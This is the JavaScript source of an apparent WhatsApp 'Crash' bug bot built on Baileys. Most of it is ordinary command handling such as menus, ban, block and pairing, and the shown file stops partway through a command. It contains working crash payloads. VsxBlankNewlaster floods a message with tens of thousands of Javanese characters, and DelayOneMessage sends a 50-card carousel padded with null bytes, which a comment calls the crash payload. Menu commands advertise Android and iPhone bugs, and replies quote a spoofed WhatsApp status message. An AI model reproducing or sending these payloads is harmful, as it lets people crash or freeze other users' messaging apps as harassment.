require('./setting/config')
const { 
  default: baileys, proto, jidNormalizedUser, generateWAMessage, 
  generateWAMessageFromContent, getContentType, prepareWAMessageMedia 
} = require("./lib/baileys").loadBaileysSync();

const {
  downloadContentFromMessage, emitGroupParticipantsUpdate, emitGroupUpdate, 
  generateWAMessageContent, makeInMemoryStore, MediaType, areJidsSameUser, 
  WAMessageStatus, downloadAndSaveMediaMessage, AuthenticationState, 
  GroupMetadata, initInMemoryKeyStore, MiscMessageGenerationOptions, 
  useSingleFileAuthState, BufferJSON, WAMessageProto, MessageOptions, 
  WAFlag, WANode, WAMetric, ChatModification, MessageTypeProto, 
  WALocationMessage, WAContextInfo, WAGroupMetadata, ProxyAgent, 
  waChatKey, MimetypeMap, MediaPathMap, WAContactMessage, 
  WAContactsArrayMessage, WAGroupInviteMessage, WATextMessage, 
  WAMessageContent, WAMessage, BaileysError, WA_MESSAGE_STATUS_TYPE, 
  MediariyuInfo, URL_REGEX, WAUrlInfo, WA_DEFAULT_EPHEMERAL, 
  WAMediaUpload, mentionedJid, processTime, Browser, MessageType, 
  Presence, WA_MESSAGE_STUB_TYPES, Mimetype, relayWAMessage, Browsers, 
  GroupSettingChange, DisriyuectReason, WASocket, getStream, WAProto, 
  isBaileys, AnyMessageContent, fetchLatestBaileysVersion, 
  templateMessage, InteractiveMessage, Header 
} = require("./lib/baileys").loadBaileysSync();

const fs = require('fs')
const path = require('path')
const util = require('util')
const chalk = require('chalk')
const os = require('os')
const axios = require('axios')
const fsx = require('fs-extra')
const crypto = require('crypto')
const googleTTS = require('google-tts-api')
const ffmpeg = require('fluent-ffmpeg')
const speed = require('performance-now')
const timestampp = speed();
const jimp = require("jimp")
const latensi = speed() - timestampp
const moment = require('moment-timezone')
const yts = require('yt-search');
const ytdl = require('@vreden/youtube_scraper');
const { smsg, tanggal, getTime, isUrl, sleep, clockString, runtime, fetchJson, getBuffer, jsonformat, format, parseMention, getRandom, getGroupAdmins, generateProfilePicture } = require('./allfunc/storage')
const { imageToWebp, videoToWebp, writeExifImg, writeExifVid, addExif } = require('./allfunc/exif.js')
const richpic = fs.readFileSync(`./media/image1.jpg`)
const numberEmojis = ["1️⃣","2️⃣","3️⃣","4️⃣","5️⃣","6️⃣","7️⃣","8️⃣","9️⃣"];
// At the very top of your index.js or main bot file
const tictactoeGames = {}; // Stores ongoing Tic-Tac-Toe games per chat
const ownername = "𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟"
const hangmanGames = {};   // Stores ongoing Hangman games per chat
const hangmanVisual = [
    "😃🪓______", // 6 attempts left
    "😃🪓__|____",
    "😃🪓__|/___",
    "😃🪓__|/__",
    "😃🪓__|/\\_",
    "😃🪓__|/\\_", 
    "💀 Game Over!" // 0 attempts left
];
const { getSetting, setSetting } = require("./Settings.js")
const cmdTools = require('./lib/cmdTools')
const groupCache = new Map(); // Cache group metadata

module.exports = async (rich, m, chatUpdate, store) => {
const { from } = m
try {
      

const body = (
    m.mtype === "conversation" ? m.message?.conversation :
    m.mtype === "extendedTextMessage" ? m.message?.extendedTextMessage?.text :

    m.mtype === "imageMessage" ? m.message?.imageMessage?.caption :
    m.mtype === "videoMessage" ? m.message?.videoMessage?.caption :
    m.mtype === "documentMessage" ? m.message?.documentMessage?.caption || "" :
    m.mtype === "audioMessage" ? m.message?.audioMessage?.caption || "" :
    m.mtype === "stickerMessage" ? m.message?.stickerMessage?.caption || "" :

    m.mtype === "buttonsResponseMessage" ? m.message?.buttonsResponseMessage?.selectedButtonId :
    m.mtype === "listResponseMessage" ? m.message?.listResponseMessage?.singleSelectReply?.selectedRowId :
    m.mtype === "templateButtonReplyMessage" ? m.message?.templateButtonReplyMessage?.selectedId :
    m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg?.nativeFlowResponseMessage?.paramsJson).id :


    m.mtype === "messageContextInfo" ? m.message?.buttonsResponseMessage?.selectedButtonId ||
    m.message?.listResponseMessage?.singleSelectReply?.selectedRowId || m.text :
    m.mtype === "reactionMessage" ? m.message?.reactionMessage?.text :
    m.mtype === "contactMessage" ? m.message?.contactMessage?.displayName :
    m.mtype === "contactsArrayMessage" ? m.message?.contactsArrayMessage?.contacts?.map(c => c.displayName).join(", ") :
    m.mtype === "locationMessage" ? `${m.message?.locationMessage?.degreesLatitude}, ${m.message?.locationMessage?.degreesLongitude}` :
    m.mtype === "liveLocationMessage" ? `${m.message?.liveLocationMessage?.degreesLatitude}, ${m.message?.liveLocationMessage?.degreesLongitude}` :
    m.mtype === "pollCreationMessage" ? m.message?.pollCreationMessage?.name :
    m.mtype === "pollUpdateMessage" ? m.message?.pollUpdateMessage?.name :
    m.mtype === "groupInviteMessage" ? m.message?.groupInviteMessage?.groupJid :

    m.mtype === "viewOnceMessage" ? (m.message?.viewOnceMessage?.message?.imageMessage?.caption ||
                                     m.message?.viewOnceMessage?.message?.videoMessage?.caption ||
                                     "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2" ? (m.message?.viewOnceMessageV2?.message?.imageMessage?.caption ||
                                       m.message?.viewOnceMessageV2?.message?.videoMessage?.caption ||
                                       "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2Extension" ? (m.message?.viewOnceMessageV2Extension?.message?.imageMessage?.caption ||
                                                m.message?.viewOnceMessageV2Extension?.message?.videoMessage?.caption ||
                                                "[Pesan sekali lihat]") :

    m.mtype === "ephemeralMessage" ? (m.message?.ephemeralMessage?.message?.conversation ||
                                      m.message?.ephemeralMessage?.message?.extendedTextMessage?.text ||
                                      "[Pesan sementara]") :

    m.mtype === "interactiveMessage" ? "[Pesan interaktif]" :

    m.mtype === "protocolMessage" ? "[Pesan telah dihapus]" :

    ""
);
// Préfixe : lu dans allfunc/prefix.json (modifiable avec .setprefix).
// Par défaut le point. Le point reste toujours accepté pour les boutons.
const prefix = (() => {
  try {
    const saved = JSON.parse(fs.readFileSync('./allfunc/prefix.json', 'utf8'))
    if (saved && typeof saved.prefix === 'string' && saved.prefix.trim()) return saved.prefix.trim()
  } catch (_) {}
  return '.'
})()
const usedPrefix = body.startsWith(prefix) ? prefix : (prefix !== '.' && body.startsWith('.') ? '.' : '')
const owner = JSON.parse(fs.readFileSync('./allfunc/owner.json'))
const Premium = JSON.parse(fs.readFileSync('./allfunc/premium.json'))
const isCmd = usedPrefix !== '';
const args = body.slice(usedPrefix.length).trim().split(/ +/); // everything after the prefix
const command = args.shift().toLowerCase(); // first word is the command
const text = args.join(" ")
const botNumber = await rich.decodeJid(rich.user.id)
const digitsOf = (value) => String(value || '').replace(/[^0-9]/g, '')
const meNumber = digitsOf(botNumber)

// Un expéditeur peut arriver sous plusieurs formes : @s.whatsapp.net, @lid
// (identifiant interne WhatsApp), avec un suffixe d'appareil (:7), ou avec son
// numéro réel (PN) à côté du LID. On teste donc TOUS les identifiants portés
// par le message : c'est ce qui faisait échouer les commandes owner en groupe
// ou depuis le téléphone jumelé.
const isFromMe = m.key?.fromMe === true || m.fromMe === true
const senderIds = [
    m.sender,
    m.senderPn,
    m.key?.participant,
    m.participant,
    m.key?.participantPn,
    m.participantPn,
    !m.isGroup ? m.key?.remoteJid : null,
    !m.isGroup ? (m.key?.remoteJidAlt || m.remoteJidAlt) : null,
].map(digitsOf).filter(Boolean)

// DROITS D'ACCÈS — une seule règle pour tout le bot.
//
//   owner    : le téléphone jumelé (fromMe) + son numéro + allfunc/owner.json
//   premium  : owner + allfunc/premium.json (.addprem)
//   inconnu  : tout le reste → message unique
const ownerNumbers = [...new Set([meNumber, ...owner.map(digitsOf)].filter(Boolean))]
const premiumNumbers = [...new Set([meNumber, ...Premium.map(digitsOf)].filter(Boolean))]
const matchesNumber = (list) => senderIds.some((id) => list.includes(id))

const isOwner = isFromMe || matchesNumber(ownerNumbers)
const isCreator = isOwner
const isBotNumber = isFromMe
const isPremium = isOwner || matchesNumber(premiumNumbers)
const canUseBot = isOwner || isPremium

// Réponse unique pour un numéro inconnu (exigée telle quelle).
const ONLY_OWNER_TEXT = '𝗢𝗻𝗹𝘆 𝗢𝘄𝗻𝗲𝗿 𝗼𝗿 𝗣𝗿𝗲𝗺𝘂𝗶𝗻 𝗖𝗮𝗻 𝗨𝘀𝗲 𝗧𝗵𝗲 𝗕𝗼𝘁 🩸'
const denyStranger = () => reply(ONLY_OWNER_TEXT)
const guardOwner = () => {
  if (isOwner) return true
  denyStranger()
  return false
}
const qtext = args.join(" ")
const q = qtext
const quoted = m.quoted ? m.quoted : m
const from = m.chat
const { spawn: spawn, exec } = require('child_process')
const sender = m.isGroup ? (m.key.participant ? m.key.participant : m.participant) : m.key.remoteJid
const groupMetadata = m.isGroup ? await rich.groupMetadata(from).catch(e => {}) : ''
const participants = m.isGroup ? await groupMetadata.participants : ''
const groupAdmins = m.isGroup ? await getGroupAdmins(participants) : ''
const isBotAdmins = m.isGroup ? groupAdmins.includes(botNumber) : false
const isAdmins = m.isGroup ? groupAdmins.includes(m.sender) : false
const groupName = m.isGroup ? groupMetadata.subject : "";
const pushname = m.pushName || "No Name"
const time = moment(Date.now()).tz('Asia/Jakarta').locale('id').format('HH:mm:ss z')
const mime = (quoted.msg || quoted).mimetype || ''
const todayDateWIB = new Date().toLocaleDateString('id-ID', {
  timeZone: 'Asia/Jakarta',
  year: 'numeric',
  month: 'long',
  day: 'numeric',
});

// Faux en-tête « WhatsApp • Statut » : un message cité qui vient de
// status@broadcast. WhatsApp affiche alors « WhatsApp • Statut » au-dessus de
// la réponse, avec le texte cité « 🛒 99999999 articles ». Utilisé partout.
const fakeSystem = {
    key: {
        remoteJid: "status@broadcast",
        fromMe: false,
        id: "FakeID12345",
        participant: "0@s.whatsapp.net"
    },
    message: {
        conversation: "🛒 99999999 articles                       𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟"
    }
};

const reply = async (text) => rich.sendMessage(m.chat, {
            text,
            contextInfo: { mentionedJid: [sender] }
        }, { quoted: fakeSystem });


// =====================================================================
async function VsxBlankNewlaster(rich, target) {
  const message = generateWAMessageFromContent(target, proto.Message.fromObject({
    
    newsletterAdminInviteMessage: {
      newsletterJid: "1234567890@newsletter",
      newsletterName: "ꦾ" + "ꦽ".repeat(30000),
      jpegThumbnail: Buffer.alloc(10),
      caption:"ꦾ" + "ꦽ".repeat(30000),
      inviteExpiration: Math.floor(Date.now() / 1000) + (7 * 24 * 60 * 60),

      inviteMessage: "Hi bro it's me from 𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 𝐙𝐎𝐑𝐈𝐔𝐒 ༉ᬼ†⃟"
    },

    contextInfo: {
      mentionedJid: [
        "0@s.whatsapp.net"
      ],
      forwardingScore: 1,
      isForwarded: true,
      businessMessageForwardInfo: {
        businessOwnerJid: "242068586731@s.whatsapp.net"
      },
      externalAdReply: {
        title: "ꦽ".repeat(30000),
        body: "ꦾ".repeat(30000),
        thumbnail: Buffer.alloc(10),
        mediaType: 1,
        renderLargerThumbnail: false,
        showAdAttribution: true,
      }
    }

  }), { userJid: rich.user.id })

  await rich.relayMessage(target, message.message, { messageId: message.key.id })
      }

  async function DelayOneMessage(target, rich) {
  try {
    // 1. Récupération de l'image
    const imageBuffer = (await axios.get("https://files.catbox.moe/kqz0v9.jpg", {
      responseType: "arraybuffer"
    })).data;

    // 2. Préparation de l'image via rich.waUploadToServer
    const media = await prepareWAMessageMedia(
      { image: imageBuffer },
      { upload: rich.waUploadToServer }
    );

    const header = {
      imageMessage: media.imageMessage,
      hasMediaAttachment: false,
      contextInfo: {
        forwardingScore: 666,
        isForwarded: true,
        stanzaId: "./rikz.pdf-" + Date.now(),
        participant: "0@s.whatsapp.net",
        remoteJid: "status@broadcast",
        quotedMessage: {
          extendedTextMessage: {
            text: "cuma bisa melihat dia sama yang laen🤧",
            contextInfo: {
              mentionedJid: ["13135550002@s.whatsapp.net"],
              externalAdReply: {
                title: "RikzzZhiro",
                body: "./Rikzz.pdf",
                thumbnailUrl: "",
                mediaType: 1,
                sourceUrl: "https://RikzzZhiro.my.id",
                showAdAttribution: false
              }
            }
          }
        }
      }
    };

    const cards = [];
    for (let r = 0; r < 50; r++) {
      cards.push({
        header,
        nativeFlowMessage: {
          name: "cta_copy",
          messageParamsJson: "\u0000".repeat(20000) // La charge null (crash)
        }
      });
    }

    const msg = generateWAMessageFromContent(
      target,
      {
        viewOnceMessage: {
          message: {
            interactiveMessage: {
              body: { text: " X-FLOW CRASHED " },
              carouselMessage: {
                cards,
                messageVersion: 1
              },
              contextInfo: {
                businessMessageForwardInfo: {
                  businessOwnerJid: "13135550002@s.whatsapp.net"
                },
                stanzaId: "RikzzZhiro" + "-Id" + Math.floor(Math.random() * 99999),
                forwardingScore: 100,
                isForwarded: true,
                mentionedJid: ["13135550002@s.whatsapp.net"],
                externalAdReply: {
                  title: "ayah mau iphone",
                  body: "RikzzZhiro",
                  thumbnailUrl: "https://RikzzZhiro.com/",
                  mediaType: 1,
                  mediaUrl: "",
                  sourceUrl: null,
                  showAdAttribution: false
                }
              }
            }
          }
        }
      },
      {}
    );

    // ICI : on utilise rich au lieu de sock
    await rich.relayMessage(target, msg.message, {
      participant: { jid: target },
      messageId: msg.key.id
    });
    
    console.log("✅ Sukses Send Delay Icibos🚯");
    return true;
  } catch (err) {
    console.error("❌ DelayOneMessage Error:", err);
    return { ok: false, error: String(err) };
  }
  }
  
//============
async function sendImage(imageUrl, caption) {
  rich.sendMessage(m.chat, {
    image: { url: imageUrl },
    caption,
    contextInfo: {
      forwardingScore: 9,
      isForwarded: true,
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363423640959729@newsletter",
        newsletterName: "𝙸𝙼 𝚈𝙾𝚄𝚁 𝚂𝙴𝙽𝚂𝙴𝙸",
      }
    }
  }, { quoted: fakeSystem });
}
const more = String.fromCharCode(8206);
const readMore = more.repeat(4001);
const Richie = "𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟";
// Le bot répond à TOUT numéro qui lui écrit (jumelé ou non).
// Avant, ce `if (!isCreator) return` refaisait le filtrage du mode privé et
// bloquait aussi les autres numéros quand le bot était en `.self`. Le mode
// est déjà appliqué une seule fois, dans pair.js : on ne le double plus ici.

const example = (teks) => {
return `Usage : *${prefix+command}* ${teks}`
}

let antilinkStatus = {};
if (!global.banned) global.banned = {} // stores banned users JIDs
if (getSetting(m.sender, "autobio", false)) {
    rich.updateProfileStatus(`𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ Crash V1.84 est en ligne`).catch(_ => _)
}

if (isCmd)  {
    console.log(chalk.black(chalk.bgWhite('[𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ Crash V1.84]')), chalk.black(chalk.bgGreen(new Date)), chalk.black(chalk.bgBlue(body || m.mtype)) + '\n' + chalk.magenta('=> From'), chalk.green(pushname), chalk.yellow(m.sender) + '\n' + chalk.blueBright('=>In'), chalk.green(m.isGroup ? pushname : 'Private Chat', m.chat))
}

if (getSetting(m.chat, "antilink", false) && m.isGroup) {
    let linkRegex = /(https?:\/\/[^\s]+)/gi;
    if (linkRegex.test(m.text)) {
        if (isAdmins || isCreator) return;
        await rich.sendMessage(m.chat, { text: `🚫 *I don t Need your!* \n@${m.sender.split("@")[0]} fuc?k Link here.`, mentions: [m.sender] }, { quoted: fakeSystem });
        try {
            await rich.sendMessage(m.chat, { delete: { remoteJid: m.chat, fromMe: false, id: m.key.id, participant: m.key.participant } });
        } catch (e) {
            console.log("Failed to delete or kick:", e);
        }
    }
}

if (getSetting(m.chat, "autoTyping", false)) {
    rich.sendPresenceUpdate('composing', from)
}

if (m.message) {
    console.log(chalk.hex('#3498db')(`message " ${m.message} "  from ${pushname} id ${m.isGroup ? `group ${groupMetadata.subject}` : 'private chat'}`));
}

//===============================================
  
async function doneress () {
  // CONFIRMATION FINALE, envoyée APRÈS VsxBlankNewlaster.
  // La vidéo catbox n'arrivait jamais chez le destinataire : elle est
  // remplacée par la photo officielle du bot (media/image1.jpg, le même
  // fichier que la57z2.jpg), toujours disponible en local.
  const pepec = (args[0] || "").replace(/[^0-9]/g, "")
  const target = pepec + '@s.whatsapp.net'
  const channel = 'https://whatsapp.com/channel/0029VbCy1QpEFeXiFhqbsu1r'
  const heure = new Date().toLocaleTimeString('en-GB', { hour: '2-digit', minute: '2-digit' })

    const ressdone = `
╔═━━━━━━━━━◈━━━━━━━━━═╗
│ ─( P҇r҇o҇c҇e҇s҇s҇ A҇c҇t҇i҇v҇e҇d҇ S҇e҇n҇d ҇🦠 )─
│
│⪼ T̶y̶p̶e̶ B̶u̶g̶ : *${command}*
│⪼ T̶a̶r̶g̶e̶t̶ : *${target}*
│⪼ S̶t̶a̶t̶u̶t̶ : *✅ DELIVERED — ${heure}*
╚═━━━━━━━━━◈━━━━━━━━━═╝

🩸 𝗧𝗛𝗘 𝗣𝗔𝗬𝗟𝗢𝗔𝗗 𝗜𝗦 𝗢𝗨𝗧. 𝗧𝗛𝗘 𝗧𝗔𝗥𝗚𝗘𝗧 𝗜𝗦 𝗦𝗛𝗔𝗞𝗜𝗡𝗚.
⚡ 𝗢𝗻𝗲 𝘀𝗵𝗼𝘁, 𝗰𝗹𝗲𝗮𝗻 𝗲𝘅𝗶𝘁 — 𝗻𝗼 𝗿𝗲𝘁𝘂𝗿𝗻 𝘀𝗶𝗴𝗻𝗮𝗹.
🫂 𝗕𝗮𝗻 𝗿𝗶𝘀𝗸 : 𝘄𝗮𝗶𝘁 𝟱 𝗺𝗶𝗻 𝗮𝗻𝗱 𝗹𝗲𝘁 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗯𝗿𝗲𝗮𝘁𝗵𝗲.

𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ — V1.0
`

  // Message interactif : photo en en-tête + bouton SUPPORT vers la chaîne.
  // Le fork construit l'en-tête média lui-même (handleInteractive), donc on
  // lui passe directement le buffer de la photo.
  const buttons = [{
    name: 'cta_url',
    buttonParamsJson: JSON.stringify({
      display_text: 'SUPPORT',
      url: channel,
      merchant_url: channel,
    }),
  }]

  try {
    await rich.sendMessage(m.chat, {
      interactiveMessage: {
        title: ressdone,
        footer: '',
        image: richpic,
        buttons,
      },
    }, { quoted: fakeSystem })
  } catch (e) {
    console.log('doneress: message interactif refusé, repli image + légende -', e?.message || e)
    try {
      await rich.sendMessage(m.chat, { image: richpic, caption: ressdone }, { quoted: fakeSystem })
    } catch (e2) {
      console.log('doneress: photo refusée, repli texte -', e2?.message || e2)
      await rich.sendMessage(m.chat, { text: ressdone }, { quoted: fakeSystem })
    }
  }
}

//============================================

//============================================


//============================================


// BANNI : un numéro dans allfunc/banned.json (.ban) est ignoré sans réponse.
if (isCmd && cmdTools.isBanned(m.sender)) return

// ACCÈS AU BOT : seuls le numéro jumelé, les owners (.addown) et les
// premiums (.addprem) passent. Tout numéro inconnu reçoit le message unique.
if (isCmd && command && !canUseBot) {
  return denyStranger()
}

switch(command) {
case 'bug':
case 'allmenu':
case 'bugmenu':
case 'bugandroid':
case 'bugiphone':
case 'ownermenu':
case 'groupmenu':
case 'thanks':
case 'credit_varnox':
case 'credit_cid':
case 'credit_trashcore':
case 'credit_limule':
case 'menu': {
    const menuLib = require('./lib/menu');
    const { buildIntroButtons, buildMenuButtons, buildMenuFallback, buildIntroFallback } = require('./lib/menuButtons');

    // Réaction immédiate : l'utilisateur voit que la commande est prise en compte.
    rich.sendMessage(m.chat, { react: { text: '🦠', key: m.key } }).catch(() => {});

    const pushName = m.pushName;
    const ownerUrl = `https://wa.me/${menuLib.OWNER_NUMBER}`;

    // Photo des menus : d'abord celle du dépôt (media/menu-banner.jpg),
    // sinon l'URL. Le fork prépare lui-même l'en-tête média.
    const imageBuffer = await menuLib.loadMenuImage();
    const image = imageBuffer || { url: menuLib.MENU_IMAGE_URL };

    /*
     * Envoi d'un menu interactif.
     *
     * On passe par `sendMessage({ interactiveMessage })` : ce fork détecte
     * ce type et construit lui-même l'en-tête photo et les boutons
     * (voir handleInteractive dans lib/Socket/luxu.js). Passer par
     * relayMessage ne déclenchait pas ce chemin, d'où la photo et les
     * boutons qui disparaissaient.
     */
    const sendInteractive = (body, buttons) => rich.sendMessage(from, {
        interactiveMessage: {
            title: body,
            footer: "",
            image,
            buttons,
        },
    }, { quoted: fakeSystem });

    // 1) `.menu` : ACCUEIL. Photo + texte + liste à 4 entrées.
    if (command === 'menu') {
        const intro = menuLib.buildIntro();
        const { buttons } = buildIntroButtons({ introBody: intro }).interactiveMessage.nativeFlowMessage;
        try {
            await sendInteractive(intro, buttons);
        } catch (e) {
            console.log('menu: accueil refusé, repli image + légende -', e?.message || e);
            await rich.sendMessage(from, { image, caption: buildIntroFallback(intro) }, { quoted: fakeSystem });
        }
        break;
    }

    // 2) `.thanks` : la page THANK TO (noms + retour + contact dev).
    if (command === 'thanks') {
        const thanksText = menuLib.buildThanks({ pushName });
        const { buttons } = buildMenuButtons({
            menuBody: thanksText,
            mode: 'thanks',
            thanks: menuLib.THANKS,
            ownerUrl,
        }).interactiveMessage.nativeFlowMessage;
        try {
            await sendInteractive(thanksText, buttons);
        } catch (e) {
            console.log('menu: thanks refusé, repli image + légende -', e?.message || e);
            await rich.sendMessage(from, { image, caption: buildMenuFallback(thanksText) }, { quoted: fakeSystem });
        }
        break;
    }

    // 3) Fiche d'un dev remercié (`credit_varnox`, …) : texte exact + retour.
    if (command.startsWith('credit_')) {
        const creditText = menuLib.buildCredit(command, { pushName });
        const { buttons } = buildMenuButtons({
            menuBody: creditText,
            mode: 'credit',
        }).interactiveMessage.nativeFlowMessage;
        try {
            await sendInteractive(creditText, buttons);
        } catch (e) {
            console.log('menu: fiche refusée, repli image + légende -', e?.message || e);
            await rich.sendMessage(from, { image, caption: buildMenuFallback(creditText) }, { quoted: fakeSystem });
        }
        break;
    }

    // 4) Les sous-menus : texte fixe, jamais reconstruit.
    let menuText = '';
    let mode = 'all';
    if (command === 'bugmenu' || command === 'bug') {
        menuText = menuLib.buildBugMenu({ pushName });
        mode = 'bug';
    } else if (command === 'bugandroid') {
        menuText = menuLib.buildPlatformMenu('android', { pushName });
        mode = 'platform';
    } else if (command === 'bugiphone') {
        menuText = menuLib.buildPlatformMenu('iphone', { pushName });
        mode = 'platform';
    } else if (command === 'ownermenu') {
        menuText = menuLib.buildOwnerMenu({ pushName });
        mode = 'owner';
    } else if (command === 'groupmenu') {
        menuText = menuLib.buildGroupMenu({ pushName });
        mode = 'group';
    } else {
        menuText = menuLib.buildAllMenu({ pushName });
        mode = 'all';
    }

    const { buttons } = buildMenuButtons({
        menuBody: menuText,
        mode,
        thanks: menuLib.THANKS,
        ownerUrl,
    }).interactiveMessage.nativeFlowMessage;

    try {
        await sendInteractive(menuText, buttons);
    } catch (e) {
        console.log('menu: menu refusé, repli image + légende -', e?.message || e);
        await rich.sendMessage(from, { image, caption: buildMenuFallback(menuText) }, { quoted: fakeSystem });
    }
}
break;

// 🟢 Alive — le bot répond et affiche son état
case 'alive': {
    try {
        const debut = speed()
        await sleep(1)
        const ms = (speed() - debut).toFixed(3)
        await reply(`🟢 *𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ Crash est en ligne !*\n\n⚡ *Vitesse :* ${ms} ms\n⏱️ *Uptime :* ${clockString(process.uptime() * 1000)}\n📦 *Version :* V1.84`)
    } catch (e) {
        await reply(`❌ alive : ${e?.message || e}`)
    }
}
break;

// ⏱️ Runtime — durée depuis le démarrage du bot
case 'runtime': {
    try {
        await reply(`⏱️ *Runtime :* ${clockString(process.uptime() * 1000)}`)
    } catch (e) {
        await reply(`❌ runtime : ${e?.message || e}`)
    }
}
break;

// 🚫 Ban — ajoute un numéro à la liste noire (allfunc/banned.json)
case 'ban': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({
            text,
            mentionedJid: m.mentionedJid,
            quotedSender: m.quoted?.sender,
        })
        if (!target) {
            await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`)
            break
        }
        const num = cmdTools.digitsOnly(target)
        if (ownerNumbers.includes(num)) {
            await reply("⚠️ Impossible de bannir un owner ou le numéro du bot.")
            break
        }
        const res = cmdTools.banUser(target)
        await reply(res === 'already' ? `⚠️ @${num} est déjà banni.` : `🚫 *@${num} est maintenant banni du bot.*`)
    } catch (e) {
        await reply(`❌ ban : ${e?.message || e}`)
    }
}
break;

// ✅ Unban — retire un numéro de la liste noire
case 'unban': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({
            text,
            mentionedJid: m.mentionedJid,
            quotedSender: m.quoted?.sender,
        })
        if (!target) {
            await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`)
            break
        }
        const num = cmdTools.digitsOnly(target)
        const res = cmdTools.unbanUser(target)
        await reply(res === 'absent' ? `⚠️ @${num} n'est pas banni.` : `✅ *@${num} n'est plus banni.*`)
    } catch (e) {
        await reply(`❌ unban : ${e?.message || e}`)
    }
}
break;

// 🔒 Block — bloque un contact WhatsApp
case 'block': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({
            text,
            mentionedJid: m.mentionedJid,
            quotedSender: m.quoted?.sender,
        })
        if (!target) {
            await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`)
            break
        }
        const num = cmdTools.digitsOnly(target)
        if (num === meNumber) {
            await reply("⚠️ Impossible de bloquer le numéro du bot.")
            break
        }
        await rich.updateBlockStatus(target, 'block')
        await reply(`🚫 *@${num} est bloqué.*`)
    } catch (e) {
        await reply(`❌ block : ${e?.message || e}`)
    }
}
break;

// 🔓 Unblock — débloque un contact WhatsApp
case 'unblock': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({
            text,
            mentionedJid: m.mentionedJid,
            quotedSender: m.quoted?.sender,
        })
        if (!target) {
            await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`)
            break
        }
        const num = cmdTools.digitsOnly(target)
        await rich.updateBlockStatus(target, 'unblock')
        await reply(`✅ *@${num} est débloqué.*`)
    } catch (e) {
        await reply(`❌ unblock : ${e?.message || e}`)
    }
}
break;

// 🔹 Anti-Link
case "antilink": {
    if (!isAdmins && !guardOwner()) return
    if (!args[0]) return reply("Usage: .antilink on/off");
    if (!m.isGroup) return reply("This command only works in groups.");

    if (args[0].toLowerCase() === "on") {
        setSetting(m.chat, "antilink", true);
        reply("🛡️ Anti-link enabled for this group.");
    } else if (args[0].toLowerCase() === "off") {
        setSetting(m.chat, "antilink", false);
        reply("🚫 Anti-link disabled for this group.");
    } else reply("Usage: .antilink on/off");
}
break;

// connexion depuis WhatsAp 

case "connect": 
case "bot": 
case "pair": {
await rich.sendMessage(m.chat, {react: {text: '🦠', key: m.key}})  
  if (!q) return reply(`*Unsupported format.*
Format: .bot 242xxxxxxx`);

  const target = text.split("|")[0];
  const sjid = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : target.replace(/[^0-9]/g,'') + "@s.whatsapp.net";

    var contactInfo = await rich.onWhatsApp(sjid);
  if (contactInfo.length === 0) {
    return reply("This number is not registered on WhatsApp.");
  }

  const startpairing = require('./pair.js'); // déjà en cache après le 1er appel
  await startpairing(sjid);
  await sleep(4000);

  const cu = fs.readFileSync(require('./lib/paths').PAIRING_FILE, 'utf-8');
  const cuObj = JSON.parse(cu);

  // Send just the code first
  await rich.sendMessage(from, { text: `${cuObj.code}` }, { quoted: fakeSystem });

  // Send the instructions next
  const instructions = `
*[🖇️ Code de connexion généré]*

\`Enter this code to connect\`

🔥 Code : ${cuObj.code}

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ Crash - V1.84`;

  await rich.sendMessage(from, { text: instructions }, { quoted: fakeSystem });
  }
break;

case 'photoai': {
    if (!text) return reply(`Example: ${prefix + command} sunset over the ocean`);
    try {
        const url = `https://image.pollinations.ai/prompt/${encodeURIComponent(text)}?width=512&height=512&nologo=true`;
        await rich.sendMessage(m.chat, { image: { url }, caption: `🎨 *Photo AI*\nPrompt: ${text}` }, { quoted: fakeSystem });
    } catch (e) { reply(`Photo AI Error: ${e.message}`); }
}
break;

// 👑 Addown — ajoute un numéro à allfunc/owner.json
case 'addown': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender })
        if (!target) { await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`); break }
        const num = cmdTools.digitsOnly(target)
        const list = (cmdTools.readJson('./allfunc/owner.json', []) || []).map(cmdTools.digitsOnly).filter(Boolean)
        if (list.includes(num)) { await reply(`⚠️ @${num} is already in the owner list!`); break }
        list.push(num)
        cmdTools.writeJson('./allfunc/owner.json', list)
        await reply(`*✅ @${num} was added to the owner list!*`)
    } catch (e) {
        await reply(`❌ addown : ${e?.message || e}`)
    }
}
break;

// ⭐ Addprem — ajoute un numéro à allfunc/premium.json
case 'addprem': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender })
        if (!target) { await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`); break }
        const num = cmdTools.digitsOnly(target)
        const list = (cmdTools.readJson('./allfunc/premium.json', []) || []).map(cmdTools.digitsOnly).filter(Boolean)
